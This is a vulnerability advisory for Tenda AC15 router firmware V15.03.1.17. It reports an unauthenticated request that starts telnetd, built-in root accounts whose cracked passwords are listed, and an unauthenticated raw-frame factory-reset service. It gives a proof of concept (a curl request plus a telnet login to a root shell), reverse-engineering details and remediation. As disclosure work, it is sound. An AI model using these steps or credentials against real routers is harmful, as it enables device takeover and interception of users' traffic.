# Tenda AC15 — Unauthenticated `/goform/telnet` starts telnetd, and factory-default UID-0 accounts give a root shell

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-306: Missing Authentication for Critical Function; CWE-798: Use of Hard-coded Credentials |
| CVSS 3.1 | 8.8 `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` (8.8 with `AV:N` when remote web management is enabled) |
| Affected firmware | `US_AC15V1.0BR_V15.03.1.17_multi_TD01.bin` (AC15 V15.03.1.17, build 2016-03-21) |
| SHA-256 | `8d6d9a617c3e9bf7b1a24977cf420afd93e6f04928783cb1286531e854f92567` |
| Vendor | Tenda |
| Firmware ID | B13-30 |
| Report date | 2026-12-28 |
| Status | Confirmed by emulation (full-system QEMU, armel) |

## CVE Submission Summary
An unauthenticated attacker who can reach the Tenda AC15 web interface can start a Telnet server with a
single HTTP GET request and log in using built-in UID-0 accounts with hard-coded passwords to obtain a root
shell. Full-system emulation confirmed unauthenticated activation of `telnetd` and root login over Telnet.
- **Affected Product & Firmware**: Tenda AC15, firmware `US_AC15V1.0BR_V15.03.1.17_multi_TD01.bin` (V15.03.1.17, build 2016-03-21)
- **Vulnerability Type & CWE**: Missing Authentication for Critical Function (CWE-306) and Use of Hard-coded Credentials (CWE-798); CVSS 3.1: 8.8 (`CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`)
- **Vulnerable Component / Function**: `/bin/httpd` — `R7WebsSecurityHandler()` (0x2dabc) and `TendaTelnet()` (0x4b1cc) at `/goform/telnet`; fixed UID-0 accounts in `/etc_ro/passwd`
- **Attack Vector & Preconditions**: Adjacent-network HTTP access (LAN by default, WAN if remote web management is enabled), no authentication, while the admin password is unset or still factory default `admin`
- **Confirmed Impact**: Unauthenticated remote root shell (UID 0) via Telnet on port 23, enabling full device and traffic compromise; a related unauthenticated link-local `tendaupload` service allows factory-reset triggering / denial of service

## Summary
The GoAhead-derived web server `/bin/httpd` of the Tenda AC15 registers a goform handler whose only job is
`system("killall -9 telnetd"); system("telnetd &")`. The request filter `R7WebsSecurityHandler()` lets
`/goform/telnet` through **without any authentication** while the stored admin password `g_Pass` is empty
(from boot until the first login) or is still the factory value `admin` (stored as base64 `YWRtaW4=`).
telnetd is not started at boot, so this one request is what puts a login service on port 23. Every account in
`/etc_ro/passwd` (`root`, `admin`, `support`, `user`, `nobody`) has UID 0 and a fixed password
(`admin`, `support`, `user`, `nobody` = `1234`; `root` = `Fireitup`). An unauthenticated attacker on the LAN
therefore gets a root shell on the router with one HTTP GET and one telnet login, as confirmed by full-system
emulation testing.

## Vulnerability Details
### 1. The authentication bypass (`bin/httpd`, `R7WebsSecurityHandler()` 0x2dabc)
Every request passes through `R7WebsSecurityHandler()` (5432 bytes). After the static whitelist (`/public/`, …)
it tests the URL prefix (URL = second argument, `[r11, #4]`):

```c
if (strncmp(url, "/goform/telnet", 14) == 0 &&
    (g_Pass[0] == 0 || strcmp(g_Pass, "YWRtaW4=") == 0))
        return 0;                     /* allowed; no Cookie is read */
```

`g_Pass` is a 64-byte `.bss` object at `0xe3e4c` (GOT slot `0xd4970`), zero at boot; `YWRtaW4=` is
base64(`admin`), the form in which the `password=` cookie carries the admin password (the write sites of
`g_Pass` were not re-traced). The bypass therefore holds (a) from boot until the first successful login and
(b) at any time while the admin password is the factory value, logged in or not. Only after the password has
been changed does the request fall through to the normal cookie check.

![image](image/1.png)

### 2. The handler (`bin/httpd`, `TendaTelnet()` 0x4b1cc)
`websFormDefine("telnet", TendaTelnet)` is called at `0x409e8`–`0x40a00`. `TendaTelnet()` runs
`system("killall -9 telnetd")` (`0x4b1f8`) and `system("telnetd &")` (`0x4b208`), writes the 21-byte body
`load telnetd success.` (`0x4b21c`) and closes the request with status 200 (`0x4b228`). `telnetd` is the
BusyBox 1.19.2 applet `/usr/sbin/telnetd`. Nothing in `etc_ro/init.d/rcS` or `etc_ro/inittab` starts telnetd,
so port 23 is closed until this handler is reached.

![image](image/2.png)

### 3. The accounts (`etc_ro/passwd`, copied to `/etc` by `rcS:14`)
| Account | UID/GID | Shell | Hash | Password |
|---|---|---|---|---|
| `root` | 0/0 | `/bin/sh` | `$1$nalENqL8$jnRFwb1x5S.ygN.3nwTbG1` (MD5-crypt) | `Fireitup` |
| `admin` | 0/0 | `/bin/sh` | `6HgsSsJIEOc2U` (DES-crypt) | `1234` |
| `support` | 0/0 | `/bin/sh` | `Ead09Ca6IhzZY` | `1234` |
| `user` | 0/0 | `/bin/sh` | `tGqcT.qjxbEik` | `1234` |
| `nobody` | 0/0 | `/bin/sh` | `VBcCXSNG7zBAY` | `1234` |

The passwords were recovered with Python `crypt` against the shipped hashes and then confirmed by logging in
to the emulated device (below). The file is read-only in the image, so the web UI cannot change these
accounts; they are independent of the admin web password.

### 4. Related finding, lower severity: `tendaupload` is a link-local service, not a firmware receiver
`etc_ro/init.d/rcS:58` starts `/bin/tendaupload` at every boot. It opens two raw packet sockets
(`socket(AF_PACKET=17, SOCK_PACKET=10, htons(0x5151))` at `0x9190`–`0x91a8`, and `htons(0x5252)` at
`0x91d4`–`0x91ec`) bound to the LAN interface `br0` (`0x9214`–`0x9270`; with `SOCK_PACKET` the address is a
`struct sockaddr_pkt`, so the `"br0"` copy is the interface name). Frames are 1116 bytes: dst MAC `[0:6]`,
src MAC `[6:12]`, EtherType `[12:14]`, `"TENDA_UPGRADE\0"` at `[14:28]`, port `[46:48]`, type `[48:50]`,
flag `[52:54]`. Type 1 makes the daemon answer with a type-3 frame carrying the `br0` MAC and switch to the
0x5252 socket; type 4 (`0x9680`–`0x9708`) makes it print `######## CONGRATULATIONS, UPDATED  #########`, run
`system("rm -fr /var/image")`, `SetValue("set_default", "1")` and `CommitCfm()`, then loop on the LED
calls. No password, key or signature is involved. The binary never writes received data anywhere (it does not
import `fwrite`; `check_fw`/`upgradefw` wrappers at `0x8fdc`/`0x8f64` are unreferenced). `set_default=1` is the
same key the authenticated web "restore factory defaults" handler sets (`httpd` `0x5ee64`–`0x5ee80`), and
`cfmd` acts on it at its next init (`0x9e84`–`0x9ec8`: `RestoreMTD(1)`, "Resetting default factory settings").
If no frame arrives within 10 s the daemon gives up (`##### NO SERVER FOUND! #####`) and also removes
`/var/image`. So this service gives an unauthenticated LAN host device discovery (MAC disclosure) and an
unauthenticated reset / denial-of-service primitive, not arbitrary firmware flashing.

![image](image/4.png)

## Proof of Concept
1. From any host on the LAN (or from the WAN if remote web management is enabled), with no cookie:
   `curl -s http://<router>/goform/telnet` → `load telnetd success.`
2. `telnet <router> 23` → `login: admin`, `Password: 1234` → shell prompt `~ #` with `Uid: 0 0 0 0`.
   `root` / `Fireitup` works as well. Script: `poc/exploit_telnet.sh`.
3. `tendaupload` (Linux, root, raw socket): `python3 poc/tendaupload_probe.py <lan-iface>` prints the
   device's reply to a type-1 discovery frame; `--finish` additionally sends the type-4 frame, which is
   state-changing on a real device (deletes `/var/image`, sets the factory-reset flag).

## Impact
A root shell on the router without any credential: full control of the traffic that passes through it (DNS
hijacking, interception), access to the configuration and Wi-Fi credentials, and persistent modification —
the firmware update chain has no signature verification (CRC32 only), so root can flash arbitrary firmware.
The attacker only needs reachability to the web interface: the LAN by default, the WAN when remote web
management is enabled.

## Suggested Remediation
1. Remove the `telnet` goform handler; if it must stay, delete the `/goform/telnet` special case
   (`httpd` `0x2dd44`–`0x2dda8`) so the request goes through the normal authentication.
2. Remove the fixed UID-0 accounts from `etc_ro/passwd` (or lock them and give them a non-login shell); do
   not ship a fixed root password.
3. `tendaupload`: authenticate the "upgrade finished" frame or drop the daemon; it must not run `rm` or set
   the factory-reset flag on an unauthenticated frame.

## Emulation Verification
Full-system QEMU emulation booted the vendor rootfs — the SquashFS image at offset `0x198C94` of the firmware
(8,700,844 bytes, byte-identical to the firmware slice), ARM EABI5 little-endian (armel), uClibc, BusyBox
1.19.2 — using `qemu-system-arm -M virt -highmem=off -cpu cortex-a15` with kernel
`vmlinuz-6.1.0-50-armmp`, an initramfs built from the vendor rootfs, `/bin/httpd` as the web daemon, guest IP
`192.168.0.1`, and host forwarding `127.0.0.1:<port> → 192.168.0.1:80`. The vendor startup steps from
`rcS` were reproduced in the guest: `cp -rf /etc_ro/* /etc/`, `cp -rf /webroot_ro/* /webroot/`
(`rcS:14-15`), `mount -t devpts devpts /dev/pts` (`rcS:21`), and starting `/bin/tendaupload &` (`rcS:58`).

Commands (driver in `poc/emu/vm_run.py`):
```sh
export PATH=$HOME/.local/go/bin:$HOME/.conda/envs/iotverify/bin:$PATH
cd <report_dir>/_work/emu
~/.conda/envs/iotverify/bin/python ../scripts/vm_run.py ./rootfs ./logs login2  "$PWD/vm"   # web + telnet
~/.conda/envs/iotverify/bin/python ../scripts/vm_run.py ./rootfs ./logs inject2 "$PWD/vm"   # raw frames
```

Observed results (boot `ReachOK` in 18.8 s; lines in brackets are driver annotations):
- Control requests: `GET /main.html` and `GET /system_upgrade.html` without a cookie → `302` to `/index.html`.
- Unauthenticated request: `GET /goform/telnet` without a cookie → body `load telnetd success.`; `ps` shows
  `telnetd`, and `netstat -ltn` shows `:::23 LISTEN`.
- Telnet login with `admin` / `1234` → `login[205]: root login on 'pts/0'`, shell prompt `~ #`, and
  `Uid: 0 0 0 0`; telnet `root` / `Fireitup` produces the same root shell. telnetd keeps listening after
  the sessions close.

![image](image/3_emulation.png)

For the link-local service, the VM was given a second NIC wired to a host TCP socket
(`-netdev socket,id=n1,listen=127.0.0.1:47311 -device virtio-net-device,netdev=n1`), enumerated as `br0`.
Frames were sent as a 4-byte big-endian length followed by the raw frame. `/proc/net/packet` showed the two
`SOCK_PACKET` sockets (Proto `5151` and `5252`) on `br0`; a type-1 frame on EtherType 0x5151 was answered
with a 1116-byte frame `dst 02:11:22:33:44:55, src 52:54:00:12:34:57, EtherType 0x5151, "TENDA_UPGRADE",
type 0x0003`; a type-4 frame on EtherType 0x5252 produced `Set All Led Blink !!!` and
`######## CONGRATULATIONS, UPDATED  #########` on the console and removed `/var/image`. With no frame
injected, the daemon exited its receive loop after 10 s (`###fd failed to recv packet!###`,
`##### NO SERVER FOUND! #####`).

![image](image/5_emulation.png)

## References
- Firmware URL: ftp://ftp.ufanet.ru/pub/firmware/Tenda/AC15/US_AC15V1.0BR_V15.03.1.17_multi_TD01.bin
- Firmware ID: B13-30
- Proof-of-concept scripts: `poc/exploit_telnet.sh`, `poc/tendaupload_probe.py`
